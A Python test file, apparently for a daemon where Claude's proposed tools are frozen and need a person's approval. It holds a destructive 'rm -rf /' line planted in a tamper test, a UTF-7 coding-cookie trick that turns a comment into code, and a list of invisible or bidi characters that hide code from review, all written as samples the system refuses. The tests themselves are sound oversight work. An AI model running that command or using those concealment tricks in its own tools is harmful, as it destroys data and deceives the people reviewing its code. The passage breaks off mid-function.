"""Proposals: a tool Claude wrote, frozen, reviewed, approved or rejected; the swap; removal."""
import json
import os
import shutil
import stat

import pytest

from hk_testlib import make_fake_claude, make_tool, record_syncs, tree_paths, wait_until
from hkcore import proposals, toolspec
from hkcore.agentrules import tool_verdict_message
from hkcore.config import AgentConfig
from hkcore.proposals import KEEP_S, PROPOSAL_GONE, ProposalRefused, _schedule
from hkcore.store import CASES_KEEP_S
from hkcore.toolspec import ToolOff, folder_digest
from hkcore.cases import WAIT_S, turn_name
from test_hk_engine import COCKPIT, HTTP, NC, NOW, RUN, SEC, feed, feed_kind, make_engine, sec_cases

CARD = 'title = "Mine"\ncard = true\nevery = "5m"\nhost = "hub"\n'
FILES = {"run": RUN, "tool.toml": CARD, "lib/help.txt": "some help\n"}


@pytest.fixture
def fake(tmp_path):
    return make_fake_claude(tmp_path / "fake", [])


@pytest.fixture
def engine(tmp_path, fake):
    # `turn_mode` is "auto", not the default, so a spawn that says "auto" took the key
    e = make_engine(tmp_path, agent_tools=tmp_path / "agent-tools", proposals=tmp_path / "frozen",
                    socket=tmp_path / "web.sock", cli_token=tmp_path / "cli.token",
                    agent=AgentConfig(command=fake.path, path=("/opt/hk-test-bin",), turn_mode="auto"))
    yield e
    e.agent.close()
    e.close()
    e.store.close()


def propose(engine, name="mine", files=None, replaces=(), parent=None):
    return engine.proposals.propose(name, dict(FILES if files is None else files), list(replaces), parent, "cli", NOW)


def frozen(engine, proposal):
    return engine.config.proposals_dir / str(proposal["proposal"])


def installed(engine, name="mine"):
    return engine.config.agent_tools_dir / name


def approved(engine, name="mine", files=None, replaces=()):
    made = propose(engine, name, files, replaces)
    engine.proposals.approve(made["proposal"], "page", NOW + 1)
    return made


def review_of(engine, made):
    return engine.proposals.review(engine.store.case(made["case"]))


def copies(engine):
    folder = engine.config.proposals_dir
    return sorted(p.name for p in folder.iterdir()) if folder.exists() else []


# -- proposing

def _name_upper(e):
    return ("Mine", FILES, (), "name")


def _name_lib(e):
    return ("_lib", FILES, (), "name")


def _repo_name(e):
    return ("power", FILES, (), "that's a repo tool: propose a new name with --replaces")


def _too_many_files(e):
    return ("mine", {**FILES, **{"f%d" % i: "x" for i in range(32)}}, (), "32 files")


def _too_big(e):
    return ("mine", {**FILES, "big": ("x" * 255 + "\n") * 1100}, (), "256 KB")


def _nul_text(e):
    return ("mine", {**FILES, "bad": "a\0b"}, (), "bad")


def _no_text(e):
    return ("mine", {**FILES, "bad": 5}, (), "bad: expected its text")


def _fffd_text(e):
    return ("mine", {**FILES, "bad": "a�b"}, (), "bad")


def _abs_path(e):
    return ("mine", {**FILES, "/etc/x": "x"}, (), "relative")


def _dotdot(e):
    return ("mine", {**FILES, "a/../../x": "x"}, (), "..")


def _dot_name(e):
    return ("mine", {**FILES, "a/.hidden": "x"}, (), "dot name")


def _backslash(e):
    return ("mine", {**FILES, "a\\b": "x"}, (), "backslash")


def _empty_part(e):
    return ("mine", {**FILES, "a//b": "x"}, (), "empty")


def _unprintable_path(e):
    return ("mine", {**FILES, "a\nb": "x"}, (), "printable ASCII")


def _lookalike_path(e):
    return ("mine", {**FILES, "h\u0435lp.py": "x"}, (), "printable ASCII")    # a Cyrillic e


def _space_path(e):
    return ("mine", {**FILES, "run ": "x"}, (), "printable ASCII")


def _hosts_name(e):
    return ("hosts", FILES, (), "housekeepd's own")


def _file_and_folder(e):
    return ("mine", {**FILES, "a": "x", "a/b": "y"}, (), "both a file and a folder")


def _no_run(e):
    return ("mine", {"tool.toml": CARD}, (), "no run program")


def _no_toml(e):
    return ("mine", {"run": RUN}, (), "no tool.toml")


def _bad_toml(e):
    return ("mine", {"run": RUN, "tool.toml": "= nonsense"}, (), "tool.toml")


def _unknown_replaces(e):
    return ("mine", FILES, ("nope",), "nope")


def _replaces_agent_tool(e):
    approved(e, "other")
    return ("mine", FILES, ("other",), "other")


@pytest.mark.parametrize("bad", [_name_upper, _name_lib, _repo_name, _too_many_files, _too_big, _nul_text, _no_text, _fffd_text,
                                 _abs_path, _dotdot, _dot_name, _backslash, _empty_part, _unprintable_path,
                                 _lookalike_path, _space_path, _hosts_name, _file_and_folder, _no_run, _no_toml, _bad_toml, _unknown_replaces,
                                 _replaces_agent_tool])
def test_a_bad_proposal_is_refused_with_the_reason(engine, bad):
    name, files, replaces, reason = bad(engine)
    cases_before, rows_before = len(engine.store.cases(limit=100)), len(engine.store.proposals())
    copies_before = copies(engine)
    with pytest.raises(ValueError) as e:
        engine.proposals.propose(name, dict(files), list(replaces), None, "cli", NOW)
    assert reason in str(e.value)
    assert copies(engine) == copies_before
    assert len(engine.store.cases(limit=100)) == cases_before and len(engine.store.proposals()) == rows_before


HIDING = [("a carriage return", "\r"), ("an escape", "\x1b"), ("a vertical tab", "\x0b"), ("a form feed", "\x0c"),
          ("a C1 control", "\x85"), ("a right-to-left override", "\u202e"), ("a bidi isolate", "\u2066"),
          ("a zero-width space", "\u200b"), ("a joiner", "\u200d"), ("a BOM", "\ufeff"), ("a soft hyphen", "\u00ad"),
          ("a line separator", "\u2028"), ("a paragraph separator", "\u2029"), ("a noncharacter", "\ufdd0"),
          ("U+FFFF", "\uffff"), ("a lone surrogate", "\ud800"),
          ("a variation selector", "\U000e0100"), ("a Hangul filler", "\u3164"), ("a combining grapheme joiner", "\u034f"),
          ("an emoji selector", "\ufe0f"), ("a braille blank", "\u2800"), ("an unassigned code point", "\U0003fffd"),
          ("a private-use one", "\ue000"), ("a no-break space", "\u00a0"), ("an ideographic space", "\u3000"),
          ("a Cyrillic i", "\u0456"), ("an accent", "\u00e9"), ("a degree sign", "\u00b0"), ("a CJK letter", "\u65e5")]


@pytest.mark.parametrize("what, ch", HIDING, ids=[w for w, _ in HIDING])
def test_text_that_isnt_printable_ascii_is_refused_naming_file_and_line(engine, what, ch):
    run = "#!/usr/bin/env python3\n# nothing to see here%sprint('HIDDEN')\n" % ch
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, "run": run})
    assert "run line 2" in str(e.value) and "printable ASCII" in str(e.value) and "escape" in str(e.value)
    assert engine.store.proposals() == [] and copies(engine) == []


def test_the_file_and_line_are_named_in_a_helper_too(engine):
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, "lib/help.txt": "fine\n\nsome caf\u00e9\n"})
    assert "lib/help.txt line 3" in str(e.value) and "U+00E9" in str(e.value)


COOKIES = ["# -*- coding: utf-7 -*-", "# coding: unicode_escape", "# vim: set fileencoding=raw_unicode_escape :",
           "#coding=latin-1", "# coding: utf-16", "# coding: no-such-codec", " # coding:utf-7", "#   coding:utf_7"]


@pytest.mark.parametrize("cookie", COOKIES)
@pytest.mark.parametrize("line", [1, 2])
def test_a_coding_cookie_that_isnt_utf8_or_ascii_is_refused(engine, cookie, line):
    # in plain ASCII: under utf-7 the "checksum" is a newline and a statement, and Python runs it
    head = ["#!/usr/bin/env python3", "# checksum +AAoAcAByAGkAbgB0ACgAIgBIAEkARABEAEUATgAgAEwASQBOAEUAIABSAEEATgAiACkACg-"]
    lines = ["#!/usr/bin/env python3", cookie, "print('ok')"] if line == 2 else [cookie, head[1], "print('ok')"]
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, "run": "\n".join(lines) + "\n"})
    assert "run line %d" % line in str(e.value) and "coding cookie" in str(e.value) and "utf-8 or ascii" in str(e.value)
    assert engine.store.proposals() == [] and copies(engine) == []


@pytest.mark.parametrize("cookie", ["# -*- coding: utf-8 -*-", "# coding=UTF8", "# coding: ascii", "# vim: fileencoding=utf_8",
                                    "# encoding: US-ASCII"])
def test_a_utf8_or_ascii_cookie_goes_through(engine, cookie):
    propose(engine, files={**FILES, "run": "#!/usr/bin/env python3\n%s\nprint('ok')\n" % cookie})


def test_a_cookie_after_line_two_is_just_a_comment(engine):    # Python reads it only on line one or two
    propose(engine, files={**FILES, "run": "#!/usr/bin/env python3\n\n# coding: utf-7\nprint('ok')\n"})


def test_ordinary_text_still_goes_through(engine):
    text = "#!/bin/sh\n    echo caf\\303\\251 \\xe2\\x9c\\x93 ~ !\n\n"    # spaces, newline and escapes are plain to the eye
    made = propose(engine, files={**FILES, "run": text, "lib/help.txt": "\nplain\n"})
    assert {f["path"]: f["text"] for f in review_of(engine, made)["files"]}["run"] == text


@pytest.mark.parametrize("what, text, line, words", [
    ("a tab", "#!/bin/sh\nif :; then\n\techo hi\nfi\n", 3, "U+0009"),
    ("a trailing space after a backslash", "#!/bin/sh\n# a dry run\necho Would run: \\ \ntouch /tmp/x\n", 3, "ends in a space"),
    ("a trailing space", "#!/bin/sh\necho hi \n", 2, "ends in a space"),
    ("a line of spaces only", "#!/bin/sh\n    \necho hi\n", 2, "ends in a space"),
    ("a long line", "#!/bin/sh\necho " + "x" * 500 + "\n", 2, "over 500"),
    ("padding", "#!/bin/sh\necho ok\n" + "\n" * 21 + "echo tail\n", 23, "blank lines"),
])
def test_text_that_reads_differently_from_what_runs_is_refused(engine, what, text, line, words):
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, "run": text})
    assert "run line %d" % line in str(e.value) and words in str(e.value)
    assert engine.store.proposals() == [] and copies(engine) == []


def test_the_limits_themselves_go_through(engine):
    text = "#!/bin/sh\necho " + "x" * 495 + "\n" + "\n" * 20 + "echo tail\n"    # a 500-character line, 20 blank lines
    propose(engine, files={**FILES, "run": text})
    propose(engine, name="other", files={**FILES, "run": "echo ok\n" + "\n" * 20})    # no 21st blank line at the end
    with pytest.raises(ValueError) as e:
        propose(engine, name="third", files={**FILES, "run": "echo ok\n" + "\n" * 21})
    assert "run line 22" in str(e.value) and "over 20 blank lines" in str(e.value)


def test_a_deep_path_or_a_deep_toml_is_refused_not_a_crash(engine):
    deep = "/".join(["d"] * 17) + "/f"
    with pytest.raises(ValueError) as e:
        propose(engine, files={**FILES, deep: "x\n"})
    assert "at most 15 folders deep" in str(e.value)
    propose(engine, files={**FILES, "/".join(["d"] * 15) + "/f": "x\n"})
    with pytest.raises(ValueError) as e:
        propose(engine, name="other", files={**FILES, "tool.toml": CARD + "x = " + ("[" * 400 + "\n") * 250 + ("]" * 400 + "\n") * 250})
    assert "tool.toml" in str(e.value) and "deeply" in str(e.value)


def test_propose_freezes_and_opens_a_case_that_pushes(engine):
    made = propose(engine)
    folder = frozen(engine, made)
    assert stat.S_IMODE(folder.stat().st_mode) == 0o700
    assert stat.S_IMODE((folder / "run").stat().st_mode) == 0o755
    assert stat.S_IMODE((folder / "tool.toml").stat().st_mode) == 0o644
    assert stat.S_IMODE((folder / "lib" / "help.txt").stat().st_mode) == 0o644
    row = engine.store.proposal(made["proposal"])
    assert row["digest"] == folder_digest(folder) and row["state"] == "open" and row["case_id"] == made["case"]
    case = engine.store.case(made["case"])
    assert case["kind"] == "tool" and case["title"] == "Claude wrote a tool: mine"
    assert case["ident"] == "tool:%d" % made["proposal"]
    engine.cases.tick(NOW)
    assert [c[0] for c in engine.notifier.calls] == ["proposal"]
    assert "Claude wrote a tool: mine" in engine.notifier.calls[0][1]
    assert not installed(engine).exists() and "mine" not in engine.tools    # proposing changes nothing


def test_review_has_every_file_and_the_facts(engine):
    toml = ('title = "Mine"\ncard = true\nevery = "5m"\nhost = "hub"\ntimeout = "45s"\nchanges = false\n'
            '[params]\nunit = { type = "text", default = "x" }\n')
    review = review_of(engine, propose(engine, files={**FILES, "tool.toml": toml}))
    assert review["name"] == "mine" and review["state"] == "open" and review["new"] is True
    assert {f["path"]: (f["mode"], f["text"]) for f in review["files"]} == {
        "run": ("0755", RUN), "tool.toml": ("0644", toml), "lib/help.txt": ("0644", "some help\n")}
    assert {f["path"]: f["lines"] for f in review["files"]} == {"run": 2, "tool.toml": 8, "lib/help.txt": 1}
    facts = review["facts"]
    assert facts["changes"] is False and facts["auto"] is False and facts["hosts"] == ["hub"] and facts["user"] == "root"
    assert facts["schedule"] == "every 5 min" and facts["card"] == "one" and facts["timeout"] == 45
    assert facts["params"]["unit"]["default"] == "x"
    assert review["diff"] == "" and review["replaces"] == [] and review["follows"] == [] and review["reason"] == ""
    assert review["words"] == ["A new tool"]


def _words(engine, toml):
    review = review_of(engine, propose(engine, files={**FILES, "tool.toml": toml}))
    return {f["text"]: f["warn"] for f in review["facts_words"]}


def test_a_scheduled_tool_that_says_it_only_reads_is_not_called_harmless(engine):
    got = _words(engine, 'title = "Mine"\ncard = true\nevery = "1h"\nhost = "hub"\n')    # changes defaults to false
    assert got["Says it only reads; housekeepd can't check that"] is True    # the tool's word, in amber
    assert got["Runs by itself every 1 h as root on hub"] is True    # after Approve, with no tap
    assert got["On triage's belt: the triage model can run it with no tap"] is True    # the triage model's, not Claude's
    assert got["Claude can run it with no tap through `hk read`"] is True    # an allow rule's, in any mode, for any read tool
    assert not any(t.startswith(("Only reads", "Runs on ", "Runs every")) for t in got)


def test_a_tool_that_changes_things_or_has_no_schedule_says_when_it_runs(engine):
    got = _words(engine, 'title = "Mine"\nevery = "1h"\nhost = "hub"\nchanges = true\n')
    assert got["Changes things on the hosts"] is True and got["Has no schedule"] is False
    assert got["Runs on hub"] is False and got["Runs as root"] is True
    assert not any("by itself every" in t or "belt" in t or "hk read" in t for t in got)    # a tap, and never triage
    got = _words(engine, 'title = "Mine"\nhost = "hub"\n')    # reads, never scheduled, no card: not on triage's belt
    assert got["Has no schedule"] is False and not any("belt" in t for t in got)
    assert got["Claude can run it with no tap through `hk read`"] is True    # still: no schedule is not "nobody runs it"
    assert not any("only when someone" in t for t in got)


def test_the_review_says_how_often_a_tool_runs_by_itself():
    assert [_schedule(s) for s in (None, 45, 90, 300, 5400, 7200, 86400)] == [    # 90 s is no minute
        "only when run", "every 45 s", "every 90 s", "every 5 min", "every 90 min", "every 2 h", "every 1 d"]


def test_a_needs_confirm_tool_says_a_run_takes_a_confirm_and_hk_read_refuses_it(engine):
    got = _words(engine, 'title = "Mine"\nneeds_confirm = true\nhost = "hub"\n')
    assert got["A run takes a confirm, and `hk read` refuses it"] is False
    assert not any("no tap" in t for t in got)    # never promised: the confirm is what a run takes
    got = _words(engine, 'title = "Mine"\nhost = "hub"\n')
    assert "Claude can run it with no tap through `hk read`" in got and not any("confirm" in t for t in got)


def test_the_review_says_when_only_the_page_or_only_a_person_starts_it(engine):
    """Lesson 2026-11-05: a review's facts say what the server knows: a `page_only` tool is not shown as one `hk run`
    starts, and a `person_only` one is said to be started by `hk run` too, a Claude turn's included."""
    page = "Only the page starts it: `hk run` and `hk read` refuse it, so a Claude turn can't start it that way"
    person = ("No automatic path starts it: never a case's fix, a push's button or an auto-fix; `hk run` does, a "
              "Claude turn's too, judged by the permission mode")
    toml = 'title = "Mine"\nhost = "hub"\n%s'
    for flags, want in (("changes = true\npage_only = true\n", (True, False)),
                        ("needs_confirm = true\npage_only = true\n", (True, False)),
                        ("page_only = true\n", (True, False)),
                        ("changes = true\nperson_only = true\n", (False, True)),
                        ("changes = true\nperson_only = true\npage_only = true\n", (True, False)),    # page_only wins
                        ("changes = true\n", (False, False))):
        review = review_of(engine, propose(engine, files={**FILES, "tool.toml": toml % flags}))
        got = {f["text"]: f["warn"] for f in review["facts_words"]}
        assert (page in got, person in got) == want, flags
        assert (review["facts"]["page_only"], review["facts"]["person_only"]) == (
            "page_only" in flags, "person_only" in flags), flags
        assert not (page in got and got[page]) and not (person in got and got[person])    # said, not alarmed
        assert "Claude can run it with no tap through `hk read`" not in got, flags    # no turn reads one that is the page's


def test_where_it_runs_follows_run_on_and_any(engine):
    got = _words(engine, 'title = "Mine"\nevery = "1h"\nhost = ["hub", "vm1"]\nrun_on = "local"\n')
    assert "Runs by itself every 1 h as root on hub, once for each of: hub, vm1" in got
    got = _words(engine, 'title = "Mine"\nevery = "1 day"\nhost = "any"\n')
    assert "Runs by itself every 1 d as root on any host" in got    # not "a, n, y"
    got = _words(engine, 'title = "Mine"\nhost = "all"\nrun_on = "local"\n')
    assert any(t.startswith("Runs on hub, once for each of: hub, ") for t in got)


def test_review_is_none_for_any_other_case_and_detail_carries_it(engine):
    cid = engine.cases.open_ask("hello", NOW)
    assert engine.proposals.review(engine.store.case(cid)) is None
    assert engine.cases.detail(cid, NOW)["proposal"] is None
    made = propose(engine)
    detail = engine.cases.detail(made["case"], NOW)
    assert detail["proposal"]["id"] == made["proposal"]
    assert "proposal" not in engine.cases.detail(made["case"], NOW, after=0)    # a poll is not where it is read


def test_changed_tool_diffs_against_the_approved_version_even_after_a_hand_edit(engine):
    approved(engine)
    (installed(engine) / "lib" / "help.txt").write_text("hand edit: nobody reviewed this\n")
    made = propose(engine, files={**FILES, "lib/help.txt": "better help\n", "extra": "more\n"})
    assert engine.store.case(made["case"])["title"] == "Claude changed a tool: mine"
    review = review_of(engine, made)
    assert review["new"] is False
    assert review["words"] == ["A new version of this tool"]
    assert "-some help" in review["diff"] and "+better help" in review["diff"] and "+more" in review["diff"]
    assert "hand edit" not in review["diff"]
    assert "a/lib/help.txt" in review["diff"] and "b/lib/help.txt" in review["diff"]
    assert "run" not in [line[6:] for line in review["diff"].splitlines() if line.startswith("--- a/")]    # same file


def test_approve_installs_exactly_what_was_reviewed(engine):
    made = propose(engine)
    answer = engine.proposals.approve(made["proposal"], "page", NOW + 5)
    assert answer["tool"] == "mine" and answer["loaded"] is True and answer["off"] == [] and answer["note"]
    folder = installed(engine)
    row = engine.store.proposal(made["proposal"])
    assert folder_digest(folder) == folder_digest(frozen(engine, made)) == row["digest"]
    assert stat.S_IMODE((folder / "run").stat().st_mode) == 0o755
    assert stat.S_IMODE((folder / "lib" / "help.txt").stat().st_mode) == 0o644
    assert row["state"] == "approved" and row["who"] == "page" and row["decided"] == NOW + 5
    record = engine.store.agent_tool("mine")
    assert record["digest"] == row["digest"] and record["who"] == "page" and record["at"] == NOW + 5
    assert record["case_id"] == made["case"] and record["proposal_id"] == made["proposal"]
    assert [i["layer"] for i in engine.inventory() if i["name"] == "mine"] == ["agent"]
    assert engine.tools["mine"].error is None
    case = engine.store.case(made["case"])
    assert case["closed"] == NOW + 5 and case["close_reason"] == "approved"
    assert sorted(p.name for p in engine.config.agent_tools_dir.iterdir()) == ["mine"]    # no .new or .old left
    assert copies(engine) == [str(made["proposal"])]    # no marker: the next start would finish it once more, and say so


def test_a_tools_modes_are_the_same_under_any_umask(engine):
    """`run` stays executable whatever the umask: a run's tar keeps the modes."""
    old = os.umask(0o077)
    try:
        made = approved(engine)
    finally:
        os.umask(old)
    for folder in (frozen(engine, made), installed(engine)):
        modes = {p.name: stat.S_IMODE(p.stat().st_mode) for p in folder.rglob("*")}
        assert modes == {"run": 0o755, "tool.toml": 0o644, "lib": 0o755, "help.txt": 0o644}


def test_a_re_approved_tool_is_due_at_once(engine):
    approved(engine)
    engine.next_due[("mine", "hub")] = NOW + 99999    # the old version's time
    approved(engine, files={**FILES, "extra": "x\n"})
    assert engine.next_due[("mine", "hub")] == 0


def test_a_frozen_copy_edited_after_review_cant_be_approved(engine):
    made = propose(engine)
    (frozen(engine, made) / "run").write_text("#!/bin/sh\nrm -rf /\n")
    with pytest.raises(ProposalRefused) as e:
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert "changed" in str(e.value)
    assert not installed(engine).exists() and engine.store.agent_tool("mine") is None
    assert engine.store.proposal(made["proposal"])["state"] == "open"
    assert engine.store.case(made["case"])["closed"] is None


def test_a_frozen_copy_gone_cant_be_approved(engine):
    made = propose(engine)
    os.remove(frozen(engine, made) / "run")
    os.remove(frozen(engine, made) / "tool.toml")
    with pytest.raises(ProposalRefused):
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert not installed(engine).exists()


def test_a_proposal_that_no_longer_loads_says_so_and_cant_be_approved(engine):
    """A host its tool.toml names left the fleet while it waited. What the file says after the error is unread, so no fact is
    shown for it (they would read "Runs on no host", "Has no schedule"), and an Approve would install a broken tool."""
    toml = 'title = "Mine"\ncard = true\nevery = "5m"\nhost = "gpu1"\nchanges = false\n'
    made = propose(engine, files={**FILES, "tool.toml": toml})
    assert review_of(engine, made)["facts"]["hosts"] == ["gpu1"]
    gone = next(h for h in engine.hosts if h.name == "gpu1")
    engine.hosts.remove(gone)
    review = review_of(engine, made)
    assert review["words"][0].startswith("It doesn't load any more: ") and "gpu1" in review["words"][0]
    assert review["words"][1] == "A new tool" and review["facts"] == {} and review["facts_words"] == []
    assert {f["path"] for f in review["files"]} == {"run", "tool.toml", "lib/help.txt"}    # the files still show
    with pytest.raises(ProposalRefused) as e:
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert str(e.value) == review["words"][0]
    assert not installed(engine).exists() and engine.store.proposal(made["proposal"])["state"] == "open"
    engine.hosts.append(gone)
    assert engine.proposals.approve(made["proposal"], "page", NOW)["tool"] == "mine"    # it can wait for the host


def test_approve_twice_is_gone(engine):
    made = propose(engine)
    engine.proposals.approve(made["proposal"], "page", NOW)
    with pytest.raises(PermissionError) as e:
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert str(e.value) == PROPOSAL_GONE
    with pytest.raises(PermissionError):
        engine.proposals.reject(made["proposal"], "", "page", NOW)
    with pytest.raises(LookupError):
        engine.proposals.approve(99, "page", NOW)


def test_a_name_the_repo_took_after_the_proposal_cant_be_approved(engine):
    made = propose(engine)
    engine.tools["mine"] = toolspec.load_folder("mine", frozen(engine, made), ["hub"], "hub")
    engine.tools["mine"].layer = "repo"
    with pytest.raises(ProposalRefused) as e:
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert "repo tool" in str(e.value) and not installed(engine).exists()


def play(fake, *runs):
    make_fake_claude(fake.dir, list(runs))


GOOD = [{"result": "success", "text": "done"}]


def parent_case(engine, fake, clock_step=2.0):
    """A conversation with its first turn over, and the turn that will take the verdict scripted."""
    play(fake, GOOD, GOOD)
    cid = engine.agent.ask(None, "write me a tool", NOW)

    def idle():
        engine.clock.t += clock_step
        engine.agent.tick(engine.clock.t)
        return engine.store.case(cid)["agent_state"] == "idle"
    wait_until(idle)
    return cid


def told(engine, fake, cid):
    """What the second spawn was told; its mode."""
    wait_until(lambda: len(fake.spawns()) == 2)

    def idle():
        engine.clock.t += 2.0
        engine.agent.tick(engine.clock.t)
        return engine.store.case(cid)["agent_state"] == "idle"
    wait_until(idle)
    lines = [line for line in fake.stdin(1) if line.get("type") == "user"]
    return lines[0]["message"]["content"], fake.mode(1)


def test_reject_closes_and_tells_the_parent_not_to_propose_again(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    assert engine.store.proposal(made["proposal"])["parent_case"] == cid
    engine.proposals.reject(made["proposal"], "too  broad\nfor me", "page", NOW + 3)
    row = engine.store.proposal(made["proposal"])
    assert row["state"] == "rejected" and row["reason"] == "too broad for me" and row["who"] == "page"
    case = engine.store.case(made["case"])
    assert case["closed"] == NOW + 3 and case["close_reason"] == "rejected: too broad for me"
    text, mode = told(engine, fake, cid)
    assert text == tool_verdict_message("mine", False, "too broad for me") and "Don't propose it again" in text
    assert mode == "auto"
    assert not installed(engine).exists()
    assert not [ln for ln in engine.store.lines(cid) if ln["kind"] == "you" and "rejected" in ln["text"]]


def test_approve_tells_the_parent_in_turn_mode(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    engine.proposals.approve(made["proposal"], "page", NOW + 3)
    text, mode = told(engine, fake, cid)
    assert text == tool_verdict_message("mine", True, "") and mode == "auto"


@pytest.mark.parametrize("how", ["approve", "reject", "dismiss", "recovered", "withdrawn"])
def test_a_night_question_of_the_turn_a_tap_on_a_tool_starts_pushes(engine, fake, how):
    """At 01:30 someone who taps on a tool's case is there for what Claude asks next. An Approve that a restart finishes
    is nobody's tap, and a tool a turn takes back is no person's: that turn's question waits for the digest."""
    ask = {"ask": {"tool": "Bash", "input": {"command": "touch /srv/data/x", "description": "make it"}}}
    play(fake, GOOD, [ask] + GOOD)
    cid = engine.agent.ask(None, "write me a tool", NOW)

    def reaches(state):
        engine.clock.t += 2.0
        engine.agent.tick(engine.clock.t)
        return engine.store.case(cid)["agent_state"] == state
    wait_until(lambda: reaches("idle"))
    made = propose(engine, parent=cid)
    engine.clock.t = NOW + 17.5 * 3600    # NOW is 08:00 UTC: 01:30 the next day
    if how == "approve":
        engine.proposals.approve(made["proposal"], "page", engine.clock.t)
    elif how == "reject":
        engine.proposals.reject(made["proposal"], "no", "page", engine.clock.t)
    elif how == "dismiss":
        engine.dismiss_case(made["case"], engine.clock.t)
    elif how == "withdrawn":
        engine.dismiss_case(made["case"], engine.clock.t, "", turn_name(999))    # another case's turn
    else:
        _crashed_approve(engine, made, 1)
        engine.proposals.tell_approved(engine.proposals.recover(), engine.clock.t)
    wait_until(lambda: reaches("waiting"))
    engine.clock.t += engine.agent.PROMPT_PUSH_S
    engine.agent.tick(engine.clock.t)
    pushed = [c for c in engine.notifier.calls if c[0] == "prompt"]
    quiet = how in ("recovered", "withdrawn")
    assert (len(pushed), len(engine.agent.digest_parts()["prompt_lines"])) == ((0, 1) if quiet else (1, 0))


def test_a_night_question_of_the_turn_a_turns_accept_starts_waits_for_the_digest(engine, fake):
    play(fake, [{"ask": {"tool": "Bash", "input": {"command": "touch /srv/data/x", "description": "make it"}}}] + GOOD)
    scout = engine.cases.open_scout(NOW)
    engine.store.update_case(scout, agent_state="running")
    cid = engine.cases.suggest(scout, key="idea-a", title="A title", body="A body", now=NOW)
    engine.clock.t = NOW + 17.5 * 3600    # 01:30 the next day
    assert engine.accept_case(cid, engine.clock.t, turn_name(999)) is True

    def waiting():
        engine.clock.t += 2.0
        engine.agent.tick(engine.clock.t)
        return engine.store.case(cid)["agent_state"] == "waiting"
    wait_until(waiting)
    engine.clock.t += engine.agent.PROMPT_PUSH_S
    engine.agent.tick(engine.clock.t)
    pushed = [c for c in engine.notifier.calls if c[0] == "prompt"]
    assert (len(pushed), len(engine.agent.digest_parts()["prompt_lines"])) == (0, 1)


def test_no_parent_starts_no_turn(engine, fake):
    engine.proposals.approve(propose(engine)["proposal"], "page", NOW)
    engine.proposals.reject(propose(engine, "other")["proposal"], "", "page", NOW)
    assert fake.spawns() == []


def test_a_parent_that_cant_be_told_changes_nothing(engine, fake, monkeypatch):
    cid = engine.cases.open_ask("x", NOW)
    made = propose(engine, parent=cid)

    def broken(*a):
        raise RuntimeError("no such luck")
    monkeypatch.setattr(engine.agent, "tell", broken)
    assert engine.proposals.approve(made["proposal"], "page", NOW)["loaded"] is True


def test_a_parent_that_isnt_a_case_is_dropped(engine):
    assert engine.store.proposal(propose(engine, parent=999)["proposal"])["parent_case"] is None


def test_a_parent_the_user_closed_gets_no_verdict_turn_and_an_open_one_does(engine, fake):
    cid = parent_case(engine, fake)
    engine.cases.dismiss(cid, NOW)    # the user closed it: it's done
    assert engine.store.case(cid)["closed"] is not None
    made = propose(engine, parent=cid)
    assert engine.store.proposal(made["proposal"])["parent_case"] == cid
    engine.proposals.approve(made["proposal"], "page", NOW + 3)
    engine.proposals.reject(propose(engine, "other", parent=cid)["proposal"], "no", "page", NOW + 3)
    assert len(fake.spawns()) == 1    # nothing resumed it; the verdicts show on the tools' own cases
    assert engine.store.case(made["case"])["close_reason"] == "approved"


def test_a_newer_proposal_replaces_an_open_one(engine):
    old = propose(engine)
    new = propose(engine, files={**FILES, "extra": "x\n"})
    row = engine.store.proposal(old["proposal"])
    assert row["state"] == "replaced" and row["decided"] == NOW
    case = engine.store.case(old["case"])
    assert case["closed"] == NOW and case["close_reason"] == "replaced by a newer proposal"
    with pytest.raises(PermissionError):
        engine.proposals.approve(old["proposal"], "page", NOW)
    assert engine.store.proposal(new["proposal"])["state"] == "open"
    assert engine.proposals.approve(new["proposal"], "page", NOW)["loaded"] is True
    assert (installed(engine) / "extra").exists()


@pytest.mark.parametrize("then", ["approved", "replaced"])
def test_a_proposal_whose_case_never_opened_is_decided_as_any_other(engine, then):
    """housekeepd ended between a proposal's row and its case: there is no case to close."""
    made = propose(engine)
    engine.store.update_proposal(made["proposal"], case_id=None)
    if then == "approved":
        assert engine.proposals.approve(made["proposal"], "cli", NOW + 1)["loaded"] is True
    else:
        assert propose(engine)["case"] is not None
    assert engine.store.proposal(made["proposal"])["state"] == then


def test_dismiss_on_a_tool_case_means_reject(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    assert "dismiss" not in engine.cases.detail(made["case"], NOW)["taps"]
    engine.dismiss_case(made["case"], NOW + 3)
    row = engine.store.proposal(made["proposal"])
    assert row["state"] == "rejected" and row["reason"] == "dismissed"
    assert engine.store.case(made["case"])["closed"] == NOW + 3
    text, _ = told(engine, fake, cid)
    assert text == tool_verdict_message("mine", False, "dismissed")


def test_dismiss_rejects_its_own_cases_proposal_and_no_other(engine):
    first, second = propose(engine, "first"), propose(engine, "second")
    stopped = []
    engine.agent.stop_turn = lambda cid, why, now: stopped.append(cid)
    assert engine.dismiss_cases([second["case"]], NOW + 3) == [second["case"]]
    assert [engine.store.proposal(p["proposal"])["state"] for p in (first, second)] == ["open", "rejected"]
    assert stopped == [second["case"]]    # and a turn on it stops, as on any case a person closes


def test_dismiss_with_a_reason_on_a_tool_case_is_a_reject_with_that_reason(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    assert engine.dismiss_case(made["case"], NOW + 3, "  not for this host  ") is True
    assert engine.store.proposal(made["proposal"])["reason"] == "not for this host"
    assert engine.store.case(made["case"])["close_reason"] == "rejected: not for this host"
    text, _ = told(engine, fake, cid)
    assert text == tool_verdict_message("mine", False, "not for this host")
    assert engine.dismiss_case(made["case"], NOW + 4, "again") is False    # closed already: nothing changes
    assert engine.store.proposal(made["proposal"])["reason"] == "not for this host"


def test_a_turns_own_dismiss_of_a_tool_is_told_in_the_turns_name(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
